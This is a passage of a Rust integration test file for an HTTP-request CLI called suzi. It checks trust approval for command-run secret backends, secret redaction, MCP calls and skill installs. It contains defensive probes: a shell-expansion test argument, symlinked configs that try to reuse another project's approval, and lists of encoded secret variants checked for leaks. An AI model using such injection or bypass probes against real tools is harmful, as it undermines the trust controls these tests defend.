    let last = server.requests().last().cloned().unwrap();
    assert!(last.target.contains("token=env-override-secret-778"));

    // Changing the command requires approval again.
    dir.write(
        "suzi.toml",
        &format!(
            "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"{}\", \"{}\", \"changed\"]\n",
            script.display(),
            log.display()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "api.http",
            "--request",
            "first",
            "--dry-run",
            "--json",
        ],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("changed since it was trusted")
            && stderr(&out).contains("suzi trust --config suzi.toml"),
        "{}",
        stderr(&out)
    );

    // CI opts in without storing approval.
    let out = suzi_with_env(
        dir.path(),
        &[
            "run",
            "api.http",
            "--request",
            "first",
            "--dry-run",
            "--json",
        ],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "1")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
}

#[cfg(unix)]
#[test]
fn command_secret_backend_never_shells_and_hides_failure_output() {
    let dir = TestDir::new("command-secret-safety");
    let server = TestServer::start();
    let xdg = dir.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    dir.write(
        "suzi.toml",
        "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"/bin/echo\", \"$CMD_EXPAND_PROBE\"]\n",
    );
    dir.write(
        "api.http",
        &format!(
            "GET {}/redact-echo?token={{{{secret:api_token}}}}\n",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[
            ("XDG_CONFIG_HOME", xdg_str),
            ("SUZI_TRUST", "1"),
            ("CMD_EXPAND_PROBE", "expanded-shell-probe"),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let last = server.requests().last().cloned().unwrap();
    assert!(
        last.target.contains("CMD_EXPAND_PROBE"),
        "literal argument was not passed directly: {}",
        last.target
    );
    assert!(
        !last.target.contains("expanded-shell-probe"),
        "shell expanded the argument: {}",
        last.target
    );
    let rendered = stdout(&out) + &stderr(&out);
    assert!(
        !rendered.contains("CMD_EXPAND_PROBE"),
        "resolved command value leaked: {rendered}"
    );

    let fail_script = dir.path().join("fail-token.sh");
    let fail_log = dir.path().join("failure-calls.log");
    dir.write(
        "fail-token.sh",
        "#!/bin/sh\nprintf 'x' >> \"$1\"\nprintf out-leak-secret\nprintf err-leak-secret >&2\nexit 9\n",
    );
    fs::set_permissions(&fail_script, fs::Permissions::from_mode(0o755)).unwrap();
    dir.write(
        "suzi.toml",
        &format!(
            "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"{}\", \"{}\"]\n",
            fail_script.display(),
            fail_log.display()
        ),
    );
    dir.write(
        "api.http",
        &format!(
            "GET {}/redact-echo?token={{{{secret:api_token}}}}\n\n###\nGET {}/redact-echo?token={{{{secret:api_token}}}}\n",
            server.base(),
            server.base()
        ),
    );
    let before = server.request_count();
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "1")],
    );
    assert_eq!(out.status.code(), Some(1), "{}", stderr(&out));
    let rendered = stdout(&out) + &stderr(&out);
    assert!(rendered.contains("exit code 9"), "{rendered}");
    assert!(rendered.contains("fail-token.sh"), "{rendered}");
    assert!(!rendered.contains("out-leak-secret"), "{rendered}");
    assert!(!rendered.contains("err-leak-secret"), "{rendered}");
    assert_eq!(
        fs::read_to_string(&fail_log).unwrap(),
        "x",
        "failing command was fetched more than once"
    );
    assert_eq!(server.request_count(), before);
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    assert_eq!(document["results"].as_array().unwrap().len(), 2);
    for result in document["results"].as_array().unwrap() {
        assert!(result["error"].as_str().unwrap().contains("exit code 9"));
    }
}

#[test]
fn concurrent_trust_approvals_keep_every_project() {
    let base = TestDir::new("trust-concurrent");
    let xdg = base.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap().to_string();
    let count = 6;
    let dirs: Vec<PathBuf> = (0..count)
        .map(|index| base.path().join(format!("project-{index}")))
        .collect();
    for (index, dir) in dirs.iter().enumerate() {
        fs::create_dir_all(dir).unwrap();
        fs::write(
            dir.join("suzi.toml"),
            format!("[[redact.allow]]\njsonpath = \"$.p{index}\"\n"),
        )
        .unwrap();
    }
    let barrier = Arc::new(std::sync::Barrier::new(count));
    let handles: Vec<_> = dirs
        .iter()
        .enumerate()
        .map(|(index, dir)| {
            let dir = dir.clone();
            let xdg = xdg_str.clone();
            let barrier = Arc::clone(&barrier);
            thread::spawn(move || {
                barrier.wait();
                let out = suzi_with_env(&dir, &["trust"], &[("XDG_CONFIG_HOME", &xdg)]);
                (index, out)
            })
        })
        .collect();
    for handle in handles {
        let (index, out) = handle.join().unwrap();
        assert_eq!(
            out.status.code(),
            Some(0),
            "project {index}: {}",
            stderr(&out)
        );
    }
    for (index, dir) in dirs.iter().enumerate() {
        let out = suzi_with_env(
            dir,
            &["config", "show", "--json"],
            &[("XDG_CONFIG_HOME", &xdg_str), ("SUZI_TRUST", "0")],
        );
        assert_eq!(
            out.status.code(),
            Some(0),
            "project {index} lost approval: {}",
            stderr(&out)
        );
    }
}

#[cfg(unix)]
#[test]
fn symlinked_project_config_cannot_reuse_another_projects_approval() {
    let base = TestDir::new("trust-symlink-config");
    let xdg = base.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    let approved = base.path().join("approved");
    let clone = base.path().join("clone");
    fs::create_dir_all(&approved).unwrap();
    fs::create_dir_all(&clone).unwrap();
    let config = "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"/bin/echo\", \"symlink-secret\"]\n";
    fs::write(approved.join("suzi.toml"), config).unwrap();
    symlink(approved.join("suzi.toml"), clone.join("suzi.toml")).unwrap();
    fs::write(
        clone.join("api.http"),
        "GET https://example.invalid/?t={{secret:api_token}}\n",
    )
    .unwrap();

    let out = suzi_with_env(&approved, &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    let out = suzi_with_env(
        &clone,
        &["run", "api.http", "--dry-run", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("not trusted"),
        "cloned symlink reused another project's approval: {}",
        stderr(&out)
    );
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));

    let out = suzi_with_env(&clone, &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let out = suzi_with_env(
        &clone,
        &["run", "api.http", "--dry-run", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert!(!stdout(&out).contains("symlink-secret"), "{}", stdout(&out));
}

#[cfg(unix)]
#[test]
fn mcp_confined_config_cannot_reuse_another_projects_approval_through_symlink() {
    use std::os::unix::fs::PermissionsExt;

    let workspace = TestDir::new("mcp-trust-symlink-config");
    let root = workspace.path();
    let xdg = root.join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    let approved = root.join("approved");
    let clone = root.join("clone");
    fs::create_dir_all(&approved).unwrap();
    fs::create_dir_all(&clone).unwrap();
    let script = approved.join("fetch.sh");
    let log = approved.join("calls.log");
    fs::write(
        &script,
        "#!/bin/sh\nprintf 'x' >> \"$1\"\nprintf 'mcp-symlink-secret-773\\n'\n",
    )
    .unwrap();
    fs::set_permissions(&script, fs::Permissions::from_mode(0o755)).unwrap();
    let config = format!(
        "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"{}\", \"{}\"]\n",
        script.display(),
        log.display()
    );
    fs::write(approved.join("suzi.toml"), &config).unwrap();
    symlink(approved.join("suzi.toml"), clone.join("suzi.toml")).unwrap();
    fs::write(
        clone.join("api.http"),
        "GET https://example.invalid/?t={{secret:api_token}}\n",
    )
    .unwrap();

    let out = suzi_with_env(&approved, &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    let input = format!(
        "{}\n{}\n{}\n",
        serde_json::json!({"jsonrpc": "2.0", "id": 1, "method": "initialize", "params": {"protocolVersion": "2025-06-18", "capabilities": {}, "clientInfo": {"name": "integration-test", "version": "0.1.0"}}}),
        serde_json::json!({"jsonrpc": "2.0", "method": "notifications/initialized"}),
        serde_json::json!({"jsonrpc": "2.0", "id": 2, "method": "tools/call", "params": {"name": "run_requests", "arguments": {"pattern": "clone/api.http", "config": "clone/suzi.toml", "dry_run": true}}}),
    );
    let (status, stdout_text, stderr_text) = run_mcp_session(
        &workspace,
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    let call = &responses[&2]["result"];
    assert_eq!(call["isError"], true, "{call}");
    let envelope = &call["structuredContent"]["error"];
    assert_eq!(envelope["code"], "config", "{call}");
    let message = envelope["message"].as_str().unwrap_or_default();
    assert!(
        message.contains("not trusted") && message.contains("suzi trust --config clone/suzi.toml"),
        "{call}"
    );
    assert!(
        !log.exists(),
        "cloned symlinked config ran the approved command"
    );

    let out = suzi_with_env(
        root,
        &["trust", "--config", "clone/suzi.toml"],
        &[("XDG_CONFIG_HOME", xdg_str)],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    let (status, stdout_text, stderr_text) = run_mcp_session(
        &workspace,
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
        &input,
    );
    assert_eq!(status.code(), Some(0), "stderr: {stderr_text}");
    let responses = parse_mcp_responses(&stdout_text, &stderr_text);
    let call = &responses[&2]["result"];
    assert_eq!(call["isError"], false, "{call}");
    assert_eq!(fs::read_to_string(&log).unwrap(), "x");
    assert!(
        !stdout_text.contains("mcp-symlink-secret-773"),
        "resolved command value leaked: {stdout_text}"
    );
}

#[cfg(unix)]
#[test]
fn command_secret_relative_program_resolves_from_config_directory_with_discovery() {
    use std::os::unix::fs::PermissionsExt;

    let dir = TestDir::new("command-relative-program");
    let xdg = dir.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    let sub = dir.path().join("sub");
    fs::create_dir_all(&sub).unwrap();
    let root_log = dir.path().join("root.log");
    let sub_log = sub.join("sub.log");
    dir.write(
        "fetch.sh",
        &format!(
            "#!/bin/sh\nprintf 'x' >> \"{}\"\nprintf 'root-relative-secret-5a\\n'\n",
            root_log.display()
        ),
    );
    fs::set_permissions(
        dir.path().join("fetch.sh"),
        fs::Permissions::from_mode(0o755),
    )
    .unwrap();
    fs::write(
        sub.join("fetch.sh"),
        format!(
            "#!/bin/sh\nprintf 'x' >> \"{}\"\nprintf 'sub-relative-secret-9z\\n'\n",
            sub_log.display()
        ),
    )
    .unwrap();
    fs::set_permissions(sub.join("fetch.sh"), fs::Permissions::from_mode(0o755)).unwrap();
    dir.write(
        "suzi.toml",
        "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"./fetch.sh\"]\n",
    );
    fs::write(
        sub.join("api.http"),
        "GET https://example.invalid/?t={{secret:api_token}}\n",
    )
    .unwrap();

    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let out = suzi_with_env(
        &sub,
        &[
            "run",
            "api.http",
            "--discover-config",
            "--dry-run",
            "--json",
        ],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(
        fs::read_to_string(&root_log).unwrap(),
        "x",
        "root script did not run"
    );
    assert!(
        !sub_log.exists(),
        "relative program resolved from the working directory instead of the config directory"
    );
    assert!(!stdout(&out).contains("root-relative-secret-5a"));
    assert!(!stdout(&out).contains("sub-relative-secret-9z"));
}

#[test]
fn trust_digest_covers_selected_secret_backend() {
    let dir = TestDir::new("trust-backend-change");
    let xdg = dir.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    dir.write(
        "suzi.toml",
        "[secrets]\nbackend = \"file\"\n\n[secrets.commands]\napi_token = [\"suzi-missing-command-for-test\"]\n",
    );
    dir.write(
        "api.http",
        "GET https://example.invalid/?t={{secret:api_token}}\n",
    );
    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));

    dir.write(
        "suzi.toml",
        "[secrets]\nbackend = \"command\"\n\n[secrets.commands]\napi_token = [\"suzi-missing-command-for-test\"]\n",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--dry-run", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("changed since it was trusted"),
        "backend change reused approval: {}",
        stderr(&out)
    );
    assert!(stdout(&out).is_empty(), "{}", stdout(&out));

    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--dry-run", "--json"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(1), "{}", stderr(&out));
    assert!(
        stdout(&out).contains("failed to run command"),
        "{}",
        stdout(&out)
    );
}

#[test]
fn project_redact_allow_requires_trust_and_works_once_approved() {
    let dir = TestDir::new("project-redact-allow-trust");
    let server = TestServer::start();
    let xdg = dir.path().join("xdg");
    let xdg_str = xdg.to_str().unwrap();
    dir.write(
        "suzi.toml",
        "[redact]\nkeys = [\"*\"]\n[[redact.allow]]\njsonpath = \"$.page.cursor\"\n",
    );
    dir.write("api.http", &format!("GET {}/redact-allow\n", server.base()));
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("not trusted") && stderr(&out).contains("suzi trust"),
        "{}",
        stderr(&out)
    );
    assert_eq!(server.request_count(), 0);

    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    assert_eq!(stdout(&out), "trusted suzi.toml\n");
    let trust_file = xdg.join("suzi/trust.toml");
    assert!(trust_file.is_file());

    // A malformed trust file fails closed.
    let saved = fs::read(&trust_file).unwrap();
    fs::write(&trust_file, "broken [").unwrap();
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("failed to parse trust file"),
        "{}",
        stderr(&out)
    );
    fs::write(&trust_file, saved).unwrap();

    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let body: Value =
        serde_json::from_str(document["results"][0]["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["page"]["cursor"], "resolved-secret-55");
    assert_eq!(body["page"]["next"], "***");
    assert_eq!(body["page"]["pin"], "***");

    // Editing the exception needs approval again.
    dir.write(
        "suzi.toml",
        "[redact]\nkeys = [\"*\"]\n[[redact.allow]]\njsonpath = \"$.page.next\"\n",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(2), "{}", stderr(&out));
    assert!(
        stderr(&out).contains("changed since it was trusted"),
        "{}",
        stderr(&out)
    );
    let out = suzi_with_env(dir.path(), &["trust"], &[("XDG_CONFIG_HOME", xdg_str)]);
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let out = suzi_with_env(
        dir.path(),
        &["run", "api.http", "--json", "--body-limit", "full"],
        &[("XDG_CONFIG_HOME", xdg_str), ("SUZI_TRUST", "0")],
    );
    assert_eq!(out.status.code(), Some(0), "{}", stderr(&out));
    let document: Value = serde_json::from_str(&stdout(&out)).unwrap();
    let body: Value =
        serde_json::from_str(document["results"][0]["response"]["body"].as_str().unwrap()).unwrap();
    assert_eq!(body["page"]["cursor"], "***");
    assert_eq!(body["page"]["next"], "cursor-shown-123");
}

#[test]
fn secret_list_missing_store_and_invalid_name() {
    let dir = TestDir::new("secretmisc");
    fs::create_dir_all(dir.path().join("empty")).unwrap();
    let out = suzi(dir.path().join("empty").as_path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "");
    assert_eq!(
        fs::read_to_string(dir.path().join("empty/.suzi/.gitignore")).unwrap(),
        "secrets.local.toml\n"
    );

    let out = suzi_piped(dir.path(), &["secret", "set", "bad-name"], "x\n");
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("invalid secret name"));
}

#[test]
fn secret_rm_removes_entry_and_is_idempotent() {
    let dir = TestDir::new("secretrm");
    let out = suzi_piped(
        dir.path(),
        &["secret", "set", "keep_token"],
        "keep-secret-111\n",
    );
    assert_eq!(out.status.code(), Some(0));
    let out = suzi_piped(
        dir.path(),
        &["secret", "set", "drop_token"],
        "drop-secret-222\n",
    );
    assert_eq!(out.status.code(), Some(0));

    let out = suzi(dir.path(), &["secret", "rm", "drop_token"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "drop_token\n");
    assert_eq!(stderr(&out), "");
    assert!(!stdout(&out).contains("drop-secret-222"));
    assert!(!stderr(&out).contains("drop-secret-222"));

    let out = suzi(dir.path(), &["secret", "list"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "keep_token\n");
    assert_eq!(
        fs::read_to_string(dir.path().join(".suzi/.gitignore")).unwrap(),
        "secrets.local.toml\n"
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let mode = fs::metadata(dir.path().join(".suzi/secrets.local.toml"))
            .unwrap()
            .permissions()
            .mode()
            & 0o777;
        assert_eq!(mode, 0o600);
    }
    assert!(!dir.path().join(".suzi/secrets.local.toml.tmp").exists());
    let store = fs::read_to_string(dir.path().join(".suzi/secrets.local.toml")).unwrap();
    assert!(store.contains("keep-secret-111"));
    assert!(!store.contains("drop-secret-222"));

    let out = suzi(dir.path(), &["secret", "rm", "drop_token"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "drop_token\n");
    assert_eq!(stderr(&out), "");

    let out = suzi(dir.path(), &["secret", "rm", "bad-name"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("invalid secret name"), "stderr: {err}");
    assert!(!err.contains("keep-secret-111"));
    assert!(!err.contains("drop-secret-222"));
}

#[test]
fn skill_check_match_missing_stale_and_conflict() {
    let dir = TestDir::new("skillcheck");
    let skill_path = dir.path().join(".claude/skills/suzi/SKILL.md");

    let out = suzi(dir.path(), &["skill", "--check"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("missing"), "stderr was: {err}");
    assert!(
        err.contains(".claude/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );
    assert!(err.contains("suzi skill"), "stderr was: {err}");

    let out = suzi(dir.path(), &["skill"]);
    assert_eq!(out.status.code(), Some(0));

    let out = suzi(dir.path(), &["skill", "--check"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), "");
    assert_eq!(stderr(&out), "");

    fs::write(&skill_path, "stale content").unwrap();
    let out = suzi(dir.path(), &["skill", "--check"]);
    assert_eq!(out.status.code(), Some(1));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("stale"), "stderr was: {err}");
    assert!(
        err.contains(".claude/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );
    assert!(err.contains("suzi skill"), "stderr was: {err}");

    let out = suzi(dir.path(), &["skill", "--stdout", "--check"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("--stdout"));
}

#[test]
fn skill_check_harness_checks_non_claude_install_paths() {
    let dir = TestDir::new("skillcheckharness");
    let out = suzi(dir.path(), &["install", "--harness", "codex", "--skill"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let out = suzi(dir.path(), &["skill", "--check", "--harness", "codex"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(stdout(&out), "");
    assert_eq!(stderr(&out), "");

    let out = suzi(dir.path(), &["skill", "--check"]);
    assert_eq!(out.status.code(), Some(1));
    assert!(stderr(&out).contains(".claude/skills/suzi/SKILL.md"));

    let codex_skill = dir.path().join(".agents/skills/suzi/SKILL.md");
    fs::write(&codex_skill, "stale").unwrap();
    let out = suzi(dir.path(), &["skill", "--check", "--harness", "codex"]);
    assert_eq!(out.status.code(), Some(1));
    let err = stderr(&out);
    assert!(err.contains("stale"), "stderr was: {err}");
    assert!(
        err.contains(".agents/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );
    assert!(
        err.contains("suzi install --harness codex --skill"),
        "stderr was: {err}"
    );

    let out = suzi(
        dir.path(),
        &[
            "skill",
            "--check",
            "--harness",
            "codex",
            "--harness",
            "opencode",
        ],
    );
    assert_eq!(out.status.code(), Some(1));
    let err = stderr(&out);
    assert!(
        err.contains(".agents/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );
    assert!(
        err.contains(".opencode/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );

    let out = suzi(dir.path(), &["skill", "--harness", "codex"]);
    assert_eq!(out.status.code(), Some(2));
    let out = suzi(dir.path(), &["skill", "--check", "--harness", "bogus"]);
    assert_eq!(out.status.code(), Some(2));
    assert!(stderr(&out).contains("unknown harness `bogus`"));
}

#[test]
fn install_opencode_jsonc_and_copilot_home_global_paths() {
    let dir = TestDir::new("installjsonccopilot");
    dir.write(
        "opencode.jsonc",
        r#"{
  // preserve this comment's settings
  "theme": "keep",
  "url": "https://example.com//path",
  "note": "say \" // hi /* not comment */",
  "glob": "http://x/*y*/z",
  "mcp": {"other": {"url": "http://x//y",},},
}"#,
    );
    let out = suzi(dir.path(), &["install", "--harness", "opencode", "--mcp"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(!dir.path().join("opencode.json").exists());
    let config: Value =
        serde_json::from_str(&fs::read_to_string(dir.path().join("opencode.jsonc")).unwrap())
            .unwrap();
    assert_eq!(config["theme"], "keep");
    assert_eq!(config["url"], "https://example.com//path");
    assert_eq!(config["note"], "say \" // hi /* not comment */");
    assert_eq!(config["glob"], "http://x/*y*/z");
    assert_eq!(config["mcp"]["other"]["url"], "http://x//y");
    assert_eq!(config["mcp"]["servers"]["suzi"]["type"], "local");

    let home = TestDir::new("installcopilot-home");
    let copilot_home = home.path().join("custom-copilot");
    let out = suzi_with_env(
        dir.path(),
        &["install", "--global", "--harness", "copilot"],
        &[
            ("HOME", &home.path().display().to_string()),
            ("COPILOT_HOME", &copilot_home.display().to_string()),
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(copilot_home.join("skills/suzi/SKILL.md").is_file());
    let config: Value =
        serde_json::from_str(&fs::read_to_string(copilot_home.join("mcp-config.json")).unwrap())
            .unwrap();
    assert_eq!(config["mcpServers"]["suzi"]["type"], "local");
    assert!(!home.path().join(".copilot").exists());
}

#[test]
fn skill_check_non_file_path_is_config_error() {
    let dir = TestDir::new("skillcheckio");
    let skill_path = dir.path().join(".claude/skills/suzi/SKILL.md");
    fs::create_dir_all(&skill_path).unwrap();

    let out = suzi(dir.path(), &["skill", "--check"]);
    assert_eq!(out.status.code(), Some(2));
    assert_eq!(stdout(&out), "");
    let err = stderr(&out);
    assert!(err.contains("error: failed to read"), "stderr was: {err}");
    assert!(
        err.contains(".claude/skills/suzi/SKILL.md"),
        "stderr was: {err}"
    );
}

#[test]
fn skill_write_overwrite_and_stdout() {
    let dir = TestDir::new("skill");
    let out = suzi(dir.path(), &["skill"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out).trim(), ".claude/skills/suzi/SKILL.md");
    let skill_path = dir.path().join(".claude/skills/suzi/SKILL.md");
    let content = fs::read_to_string(&skill_path).unwrap();
    assert!(content.contains("--dry-run"));
    assert!(content.contains(".suzi/secrets.local.toml"));
    assert!(content.contains("not scanned"));

    fs::write(&skill_path, "stale").unwrap();
    let out = suzi(dir.path(), &["skill"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(fs::read_to_string(&skill_path).unwrap(), content);

    let fresh = TestDir::new("skillstdout");
    let out = suzi(fresh.path(), &["skill", "--stdout"]);
    assert_eq!(out.status.code(), Some(0));
    assert_eq!(stdout(&out), content);
    assert!(!fresh.path().join(".claude").exists());
}

#[test]
fn combined_dry_run_json() {
    let dir = TestDir::new("dryjson");
    let server = TestServer::start();
    dir.write(
        "dry.http",
        &format!(
            "# @name dry\nGET {}/x?t={{{{secret:dry_tok}}}}\n",
            server.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "dry.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_DRY_TOK", "dry-secret-abc")],
    );
    assert_eq!(out.status.code(), Some(0));
    let value = json(&out);
    let result = value["results"][0].as_object().unwrap();
    assert_eq!(result["status"], Value::Null);
    assert_eq!(result["error"], Value::Null);
    assert_eq!(result["duration_ms"], 0);
    assert_eq!(result["assertions"], serde_json::json!([]));
    assert!(!result.contains_key("response"));
    assert!(result["url"].as_str().unwrap().contains("t=***"));
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
    assert!(!stdout(&out).contains("dry-secret-abc"));
    assert!(!stdout(&out).contains("DRY-RUN"));
    assert_eq!(server.request_count(), 0);

    dir.write(
        "missing.http",
        &format!("GET {}/x?t={{{{missing_x}}}}\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "missing.http", "--dry-run", "--json"]);
    assert_eq!(out.status.code(), Some(1));
    let value = json(&out);
    assert!(
        value["results"][0]["error"]
            .as_str()
            .unwrap()
            .contains("missing variable `missing_x`")
    );
    assert_eq!(value["results"][0]["status"], Value::Null);
    assert!(
        !value["results"][0]
            .as_object()
            .unwrap()
            .contains_key("response")
    );
}

#[test]
fn non_2xx_without_assert_passes() {
    let dir = TestDir::new("non2xx");
    let server = TestServer::start();
    dir.write(
        "status.http",
        &format!("GET {}/status/503\n", server.base()),
    );
    let out = suzi(dir.path(), &["run", "status.http", "--json"]);
    assert_eq!(out.status.code(), Some(0));
    let value = json(&out);
    assert_eq!(value["results"][0]["status"], 503);
    assert!(value["results"][0]["error"].is_null());
    assert_eq!(
        value["summary"],
        serde_json::json!({"total": 1, "passed": 1, "failed": 0})
    );
}

#[test]
fn status_and_body_regex_capture_chain_and_redaction() {
    let dir = TestDir::new("regexcapture");
    let server = TestServer::start();
    dir.write(
        "captures.http",
        &format!(
            "\
# @name source
# @capture code = status
# @capture cap = body regex id=([^;]+)
# @capture full = body regex id=[^;]+
# @capture group = body regex (alpha-[0-9a-f]+).*; id=([^;]+)
# @capture tricky = body regex tricky=([^;]+)
# @capture ctype = header content-type
GET {}/text-capture

###
# @name use
# @assert status == 200
GET {}/redact-echo?cap={{{{cap}}}}&tricky={{{{tricky}}}}&code={{{{code}}}}
X-Custom: {{{{tricky}}}}
X-Cap: {{{{cap}}}}
X-Full: {{{{full}}}}

###
# @name b64
# @assert status == 200
GET {}/redact-base64?cap={{{{cap}}}}&code={{{{code}}}}
X-Cap: {{{{cap}}}}
",
            server.base(),
            server.base(),
            server.base()
        ),
    );
    let out = suzi(dir.path(), &["run", "captures.http", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let stdout_text = stdout(&out);
    let stderr_text = stderr(&out);
    let leaks = [
        "cap?a>bc?z",
        "id=cap?a>bc?z",
        "alpha-7f3a",
        TRICKY_SECRET,
        "Y2FwP2E+YmM/eg==",
        "Y2FwP2E+YmM/eg",
        "Y2FwP2E-YmM_eg==",
        "Y2FwP2E-YmM_eg",
        r"Y2FwP2E+YmM\/eg==",
        r"Y2FwP2E\u002BYmM\u002feg==",
        "Y2FwP2E%2BYmM%2Feg%3D%3D",
    ];
    for leak in leaks {
        assert!(
            !stdout_text.contains(leak),
            "json output leaked {leak:?}: {stdout_text}"
        );
        assert!(
            !stderr_text.contains(leak),
            "stderr leaked {leak:?}: {stderr_text}"
        );
    }
    assert_no_tricky_leak(&stdout_text, &stderr_text, "regex capture run");

    let value = json(&out);
    assert_eq!(
        value["summary"],
